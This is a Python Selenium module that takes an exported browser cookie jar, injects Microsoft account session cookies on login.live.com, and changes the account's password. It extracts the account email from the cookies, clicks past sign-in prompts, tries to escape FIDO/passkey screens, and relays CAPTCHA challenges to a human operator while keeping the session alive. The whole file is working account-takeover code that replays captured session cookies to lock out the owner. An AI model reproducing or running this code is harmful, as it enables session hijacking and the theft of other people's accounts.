"""Change an account password from an exported cookie jar.

Everything injects on login.live.com. account.microsoft.com timeouts are what
surfaced as "network error", so RP hosts are never the injection target.

The CAPTCHA half is split: this module returns a live driver plus the challenge
on stage="captcha", and submit_captcha_answer() resumes from there once the
user types it. The browser is never torn down between the two.
"""

import json
import os
import time
import traceback
from urllib.parse import unquote

import pycountry
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import (
    InvalidCookieDomainException,
    NoSuchElementException,
    TimeoutException,
    UnableToSetCookieException,
    WebDriverException,
)

from automation.captcha import download_captcha
from automation.driver import create_driver

ALLOWED = {"name", "value", "path", "domain", "secure", "httpOnly", "expiry", "sameSite"}
SAMESITE = {
    "no_restriction": "None", "none": "None",
    "lax": "Lax", "strict": "Strict", "unspecified": None,
}
COUNTRIES = {country.name for country in pycountry.countries}

AUTH_HOST = "https://login.live.com/"
CHANGE_URL = "https://account.live.com/password/Change"
PROOFS_URL = "https://account.live.com/proofs/manage"
SUMMARY_URL = "https://account.live.com/summarypage.aspx"
LOGIN_URL = AUTH_HOST

PROFILE_LOAD_TIMEOUT = 12
SUMMARY_LOAD_TIMEOUT = 20
MAIN_LOAD_TIMEOUT = 45
INJECT_TIMEOUT = 25

HOSTS = (
    ("live.com", "https://account.live.com/"),
    ("microsoftonline.com", "https://login.microsoftonline.com/"),
    ("microsoft.com", "https://account.microsoft.com/"),
)

CHOOSER_SELECTORS = (
    "//div[@data-testid='tile']",
    "//div[@role='button']",
    "//div[contains(@class,'tile')]",
)
EMAIL_SELECTORS = ("#usernameEntry", "#i0116", "input[name='loginfmt']", "input[type='email']")
PROMPT_LABELS = ("Yes", "Continue", "Stay signed in", "Next")

CAPTCHA_IMG_SELECTORS = (
    '//img[contains(@src, "GetHIPData")]',
    '//img[contains(@id, "hip")]',
    '//img[contains(@class, "hip")]',
)
CAPTCHA_INPUT_SELECTORS = (
    "input[name='hipField']",
    "#hipField",
    "input[id*='hip']",
    "input[name*='captcha']",
    "input[id*='Captcha']",
    "input[type='text'][maxlength='7']",
)
SUBMIT_SELECTORS = (
    "#i0276",
    "input[type='submit']",
    "button[type='submit']",
    "#i0281",
    "input[id='idSIButton9']",
)

NAME_SELECTORS = (
    "#fullName",
    "span#fullName",
    "#displayName",
    "span.DisplayName",
    "div[class*='DisplayName']",
)

FIDO_URL_MARKERS = ("bridge/fido", "/fido")
FIDO_TITLE_MARKERS = ("get your phone ready", "sign in with your phone")
FIDO_ESCAPES = (
    "Use your password instead",
    "Other ways to sign in",
    "Sign in another way",
    "Skip for now",
    "Cancel",
)

NET_ERROR_MARKERS = (
    "this site can't be reached",
    "this site can’t be reached",
    "err_name_not_resolved",
    "err_connection",
    "err_timed_out",
    "err_internet_disconnected",
    "err_address_unreachable",
)

REJECT_MARKERS = ("isn't valid", "not valid", "too weak", "already used", "was used before")
WRONG_CAPTCHA_MARKERS = ("incorrect", "didn't match", "try again", "doesn't match")
CURRENT_PW_MARKERS = ("current password", "enter your current")

AUTH_COOKIES = ("__Host-MSAAUTHP", "__Host-MSAAUTH")

DATA_DIR = os.environ.get("DATA_DIR") or os.path.join(
    os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "data"
)


def clean_text(text):
    if not text:
        return ""
    return "".join(ch for ch in str(text) if ord(ch) <= 0xFFFF)


def parse_cookies(raw):
    """Netscape cookie file (tab separated, 7 columns) or a JSON array."""
    raw = (raw or "").strip()
    if not raw:
        return []

    if raw.startswith("["):
        try:
            parsed = json.loads(raw)
        except json.JSONDecodeError:
            return []
        return parsed if isinstance(parsed, list) else []

    out = []
    for line in raw.splitlines():
        line = line.strip("\r")
        if not line.strip() or line.startswith("#"):
            continue
        parts = line.split("\t")
        if len(parts) < 7:
            continue
        domain, _flag, path, secure, expiry, name, value = parts[:7]
        out.append({
            "domain": domain,
            "path": path or "/",
            "secure": secure.upper() == "TRUE",
            "expiry": int(expiry) if expiry.isdigit() else None,
            "name": name,
            "value": value,
        })
    return out


def host_for(domain):
    """Kept for callers that still ask. Everything lands on live.com now."""
    return AUTH_HOST


def normalize(cookie, now):
    out = {}
    for key, val in cookie.items():
        if key not in ALLOWED:
            continue
        if key == "sameSite":
            val = SAMESITE.get(str(val).lower(), val)
            if val is None:
                continue
        if key == "expiry":
            try:
                stamp = int(float(val))
            except (TypeError, ValueError):
                stamp = None
            if stamp and stamp > now:
                out["expiry"] = stamp
            continue
        if key in ("secure", "httpOnly"):
            val = bool(val)
        out[key] = val

    if out.get("name", "").startswith("__Host-"):
        out.pop("domain", None)
        out["path"] = "/"
        out["secure"] = True
    else:
        out.setdefault("domain", ".live.com")
        out.setdefault("path", "/")
    return out


def _buckets(cookies):
    """Single bucket. Splitting by host was the source of the network errors."""
    return {AUTH_HOST: list(cookies)}


def _identity(cookies):
    email = cid = None
    for cookie in cookies:
        if cookie.get("name") == "MSPPre" and not email:
            email = unquote(str(cookie.get("value", "")).split("|")[0])
        elif cookie.get("name") == "MSPCID" and not cid:
            cid = cookie.get("value")
    return email, cid


def _has_auth_cookie(cookies):
    names = {c.get("name") for c in cookies}
    return any(name in names for name in AUTH_COOKIES)


def _visible_password_fields(driver):
    out = []
    try:
        elements = driver.find_elements(By.CSS_SELECTOR, "input[type='password']")
    except WebDriverException:
        return out
    for element in elements:
        try:
            if element.is_displayed():
                out.append(element)
        except WebDriverException:
            pass
    return out


def _wait_fields(driver, timeout=10):
    deadline = time.time() + timeout
    fields = _visible_password_fields(driver)
    while time.time() < deadline and len(fields) < 2:
        time.sleep(0.5)
        fields = _visible_password_fields(driver)
    return fields


def _wait_ready(driver, timeout=20):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            if driver.execute_script("return document.readyState") == "complete":
                return True
        except WebDriverException:
            pass
        time.sleep(0.5)
    return False


def _page(driver):
    try:
        return (driver.current_url or ""), (driver.title or "")
    except WebDriverException:
        return "", ""


def _source(driver):
    try:
        return driver.page_source.lower()
    except WebDriverException:
        return ""


def _is_fido(driver):
    url, title = _page(driver)
    url, title = url.lower(), title.lower()
    return any(m in url for m in FIDO_URL_MARKERS) or any(m in title for m in FIDO_TITLE_MARKERS)


def _is_net_error(driver):
    """An unreadable page IS the network error — the old version returned
    False here, so real failures fell through to the form path."""
    try:
        source = driver.page_source.lower()
    except WebDriverException as exc:
        print(f"[cookies] page_source unreadable: {type(exc).__name__}: {exc}")
        return True
    if not source.strip():
        return True
    return any(marker in source for marker in NET_ERROR_MARKERS)


def _has_captcha(driver):
    for selector in CAPTCHA_IMG_SELECTORS:
        try:
            for element in driver.find_elements(By.XPATH, selector):
                if element.is_displayed():
                    return True
        except WebDriverException:
            continue
    return False


def _escape_fido(driver):
    if not _is_fido(driver):
        return False
    for label in FIDO_ESCAPES:
        try:
            for element in driver.find_elements(
                By.XPATH,
                f"//button[normalize-space()='{label}'] | "
                f"//a[normalize-space()='{label}'] | "
                f"//*[@role='button'][normalize-space()='{label}'] | "
                f"//*[@id='idBtn_Back']",
            ):
                try:
                    if not element.is_displayed():
                        continue
                    element.click()
                    print(f"[cookies] escaped fido via {label!r}")
                    time.sleep(3)
                    return True
                except WebDriverException:
                    continue
        except WebDriverException:
            continue
    try:
        driver.get(LOGIN_URL)
        _wait_ready(driver, 15)
        print("[cookies] fido bridge unreachable, reset to sign-in")
        return True
    except TimeoutException:
        return False


def _goto(driver, url, tries=2, ready=20, load_timeout=MAIN_LOAD_TIMEOUT):
    try:
        driver.set_page_load_timeout(load_timeout)
    except WebDriverException:
        pass
    try:
        for attempt in range(tries):
            try:
                driver.get(url)
                _wait_ready(driver, ready)
                if not _is_net_error(driver):
                    return True
                print(f"[cookies] network error on {url} (try {attempt + 1}/{tries})")
            except TimeoutException:
                print(f"[cookies] timeout loading {url} (try {attempt + 1}/{tries})")
            if attempt + 1 < tries:
                time.sleep(2)
        return False
    finally:
        try:
            driver.set_page_load_timeout(MAIN_LOAD_TIMEOUT)
        except WebDriverException:
            pass


def _submit_email(driver, email):
    for selector in EMAIL_SELECTORS:
        try:
            field = driver.find_element(By.CSS_SELECTOR, selector)
            if not field.is_displayed() or field.get_attribute("value"):
                continue
            field.clear()
            field.send_keys(clean_text(email))
            field.send_keys(Keys.RETURN)
            print("[cookies] filled email on sign-in page")
            time.sleep(3)
            return True
        except WebDriverException:
            continue
    return False


def _settle(driver, email, timeout=25):
    deadline = time.time() + timeout
    tried_email = False

    while time.time() < deadline:
        if _visible_password_fields(driver):
            return "form"

        source = _source(driver)
        if not source:
            return "net"
        if "password has been changed" in source or "your password was changed" in source:
            return "done"

        if _is_fido(driver):
            if _escape_fido(driver):
                continue
            return "fido"

        if any(marker in source for marker in NET_ERROR_MARKERS):
            return "net"

        clicked = False
        for selector in CHOOSER_SELECTORS:
            try:
                for element in driver.find_elements(By.XPATH, selector):
                    try:
                        if not element.is_displayed():
                            continue
                        if email.lower() not in (element.text or "").lower():
                            continue
                        element.click()
                        print("[cookies] clicked account tile")
                        clicked = True
                        time.sleep(2)
                        break
                    except WebDriverException:
                        continue
            except WebDriverException:
                continue
            if clicked:
                break

        if clicked:
            continue

        if not tried_email and any(
            s.lstrip("#") in source or "loginfmt" in source for s in EMAIL_SELECTORS
        ):
            if _submit_email(driver, email):
                tried_email = True
                time.sleep(3)
                continue

        for label in PROMPT_LABELS:
            try:
                for element in driver.find_elements(
                    By.XPATH,
                    f"//button[normalize-space()='{label}'] | "
                    f"//input[@type='submit'][@value='{label}']",
                ):
                    try:
                        if not element.is_displayed():
                            continue
                        element.click()
                        print(f"[cookies] pressed {label!r}")
                        clicked = True
                        time.sleep(2)
                        break
                    except WebDriverException:
                        continue
            except WebDriverException:
                continue
            if clicked:
                break

        time.sleep(1)

    return "timeout"


def inject_cookies(driver, cookies, email=None):
    """Land on the auth host, add every cookie, refresh. Returns (added, failed)."""
    if not _goto(driver, AUTH_HOST, tries=3, ready=INJECT_TIMEOUT, load_timeout=INJECT_TIMEOUT):
        raise RuntimeError(f"could not reach {AUTH_HOST} to inject cookies")

    if email:
        _submit_email(driver, email)
        time.sleep(2)

    added = failed = 0
    for cookie in cookies:
        name = cookie.get("name", "?")
        try:
            driver.add_cookie(cookie)
            added += 1
        except (InvalidCookieDomainException, UnableToSetCookieException) as exc:
            failed += 1
            print(f"[cookies] {name} rejected: {type(exc).__name__}: {exc}")
        except WebDriverException as exc:
            failed += 1
            print(f"[cookies] {name} error: {type(exc).__name__}: {exc}")

    print(f"[cookies] injected {added}, rejected {failed}")
    if not added:
        raise RuntimeError(f"no cookies accepted ({failed} rejected)")

    driver.refresh()
    _wait_ready(driver, INJECT_TIMEOUT)
    return added, failed


def _fill_and_submit(driver, text):
    for selector in CAPTCHA_INPUT_SELECTORS:
        try:
            for field in driver.find_elements(By.CSS_SELECTOR, selector):
                try:
                    if not field.is_displayed():
                        continue
                except WebDriverException:
                    continue
                field.clear()
                field.send_keys(clean_text(text))
                for sel in SUBMIT_SELECTORS:
                    try:
                        for button in driver.find_elements(By.CSS_SELECTOR, sel):
                            try:
                                if button.is_displayed():
                                    button.click()
                                    return True
                            except WebDriverException:
                                continue
                    except WebDriverException:
                        continue
                field.send_keys(Keys.RETURN)
                return True
        except WebDriverException:
            continue
    return False


def submit_captcha_answer(driver, text, newpass=None):
    """Resume after the user types the challenge. Returns a result dict;
    {"retry": True} means a fresh challenge was issued."""
    if not _fill_and_submit(driver, text):
        return {"ok": False, "error": "form_not_found",
                "detail": "no captcha input on the page"}

    time.sleep(4)
    source = _source(driver)

    if "password has been changed" in source or "your password was changed" in source:
        return {"ok": True, "stage": "done", "password": newpass}

    if _has_captcha(driver):
        return {"ok": False, "retry": True, "stage": "captcha",
                "captcha": download_captcha(driver), "detail": "new challenge issued"}

    if any(marker in source for marker in WRONG_CAPTCHA_MARKERS):
        return {"ok": False, "retry": True, "stage": "captcha",
                "captcha": download_captcha(driver), "detail": "answer rejected"}

    if any(marker in source for marker in CURRENT_PW_MARKERS):
        return {"ok": False, "error": "current_password_required"}

    if any(marker in source for marker in REJECT_MARKERS):
        return {"ok": False, "error": "rejected", "detail": "new password refused"}

    if _visible_password_fields(driver):
        return {"ok": False, "error": "unverified",
                "detail": "still on the form after submit"}

    return {"ok": True, "stage": "submitted", "password": newpass}


def _summary(driver):
    bits = {}
    for selector in NAME_SELECTORS:
        try:
            for element in driver.find_elements(By.CSS_SELECTOR, selector):
                text = (element.text or "").strip()
                if text:
                    bits["name"] = text[:60]
                    break
        except WebDriverException:
            continue
        if bits.get("name"):
            break
    return bits


def change_password_with_cookies(cookie_raw, new_password, uid=None, headless=True):
    """Change a password from an exported jar.

    Never raises for a flow failure — only infra errors surface as stage
    "error". stage "captcha" carries the live driver so the caller can keep the
    session alive for the answer.
    """
    stamp = time.time()
    raw = parse_cookies(cookie_raw)
    if not raw:
        return {"ok": False, "error": "unparsable",
                "detail": "no cookies found in the input"}

    cookies = [normalize(c, stamp) for c in raw if c.get("name")]
    if not cookies:
        return {"ok": False, "error": "unparsable",
                "detail": f"{len(raw)} lines parsed, none usable"}

    if not _has_auth_cookie(cookies):
        return {"ok": False, "error": "no_auth_cookie",
                "detail": "no __Host-MSAAUTHP / __Host-MSAAUTH in the jar"}

    email, cid = _identity(cookies)
    if not email:
        return {"ok": False, "error": "no_identity", "cid": cid,
                "detail": "MSPPre missing or empty"}

    print(f"[cookies] kept={len(cookies)} email={email} cid={bool(cid)}")

    driver = None
    try:
        driver = create_driver(headless=headless)

        # preset via CDP so nothing races the jar before the first refresh
        try:
            driver.execute_cdp_cmd("Network.enable", {})
            for cookie in cookies:
                params = {
                    "name": cookie["name"], "value": cookie["value"],
                    "path": cookie.get("path", "/"),
                    "secure": bool(cookie.get("secure")),
                    "httpOnly": bool(cookie.get("httpOnly")),
                }
                if cookie.get("domain"):
                    params["domain"] = cookie["domain"]
                if cookie.get("expiry"):
                    params["expires"] = int(cookie["expiry"])
                try:
                    driver.execute_cdp_cmd("Network.setCookie", params)
                except WebDriverException:
                    pass
        except WebDriverException as exc:
            print(f"[cookies] CDP preset skipped: {type(exc).__name__}")

        added, failed = inject_cookies(driver, cookies, email=email)

        target = CHANGE_URL if _goto(driver, CHANGE_URL, tries=2,
                                     ready=PROFILE_LOAD_TIMEOUT,
                                     load_timeout=MAIN_LOAD_TIMEOUT) else None
        if target:
            outcome = _settle(driver, email)
        else:
            outcome = "net"
        print(f"[cookies] settle -> {outcome}")

        if outcome == "net":
            _goto(driver, AUTH_HOST, tries=2, ready=INJECT_TIMEOUT, load_timeout=INJECT_TIMEOUT)
            outcome = _settle(driver, email)

        if outcome == "timeout":
            _goto(driver, SUMMARY_URL, tries=2, ready=SUMMARY_LOAD_TIMEOUT,
                  load_timeout=SUMMARY_LOAD_TIMEOUT)
            outcome = _settle(driver, email)

        if outcome == "fido":
            return {"ok": False, "error": "fido_bridge", "email": email,
                    "driver": driver, "injected": added, "rejected": failed}

        if outcome == "net":
            return {"ok": False, "error": "network", "email": email,
                    "detail": f"{added} injected, {failed} rejected, page never loaded",
                    "driver": driver}

        if outcome == "done":
            return {"ok": True, "stage": "done", "email": email,
                    "password": new_password, "driver": driver}

        fields = _wait_fields(driver, 10) if outcome == "form" else []
        if len(fields) < 2:
            summary = _summary(driver) if outcome != "form" else {}
            return {"ok": False, "error": "form_not_found", "email": email,
                    "detail": f"settle={outcome}, {len(fields)} password field(s)",
                    "injected": added, "driver": driver, **summary}

        extra = _summary(driver)
        captcha_img = download_captcha(driver)
        fields[0].clear()
        fields[0].send_keys(clean_text(new_password))
        time.sleep(0.7)
        fields[1].clear()
        fields[1].send_keys(clean_text(new_password))
        time.sleep(0.5)

        if _has_captcha(driver):
            print("[cookies] captcha present, handing back to the caller")
            return {
                "ok": False, "stage": "captcha", "error": "captcha",
                "driver": driver, "captcha": captcha_img, "attempt": 1,
                "link": driver.current_url, "email": email,
                "password": new_password, "cid": cid,
                **extra,
            }

        for sel in SUBMIT_SELECTORS:
            try:
                for button in driver.find_elements(By.CSS_SELECTOR, sel):
                    if button.is_displayed():
                        button.click()
                        break
                else:
                    continue
                break
            except WebDriverException:
                continue
        else:
            fields[1].send_keys(Keys.RETURN)

        time.sleep(5)
        source = _source(driver)
        if "password has been changed" in source or "your password was changed" in source:
            return {"ok": True, "stage": "done", "email": email,
                    "password": new_password, "driver": driver, **extra}

        if _has_captcha(driver):
            return {
                "ok": False, "stage": "captcha", "error": "captcha",
                "driver": driver, "captcha": download_captcha(driver), "attempt": 1,
                "link": driver.current_url, "email": email,
                "password": new_password, "cid": cid, **extra,
            }

        if any(marker in source for marker in CURRENT_PW_MARKERS):
            return {"ok": False, "error": "current_password_required",
                    "email": email, "driver": driver, **extra}
        if any(marker in source for marker in REJECT_MARKERS):
            return {"ok": False, "error": "rejected", "email": email,
                    "driver": driver, "detail": "password refused", **extra}

        return {"ok": False, "error": "unverified", "email": email,
                "driver": driver, "detail": "submitted, no confirmation",
                **extra}

    except Exception as exc:
        print(f"[cookies] failed: {type(exc).__name__}: {exc}")
        traceback.print_exc()
        return {"ok": False, "error": "error", "email": email if 'email' in dir() else None,
                "detail": f"{type(exc).__name__}: {exc}",
                "driver": driver}
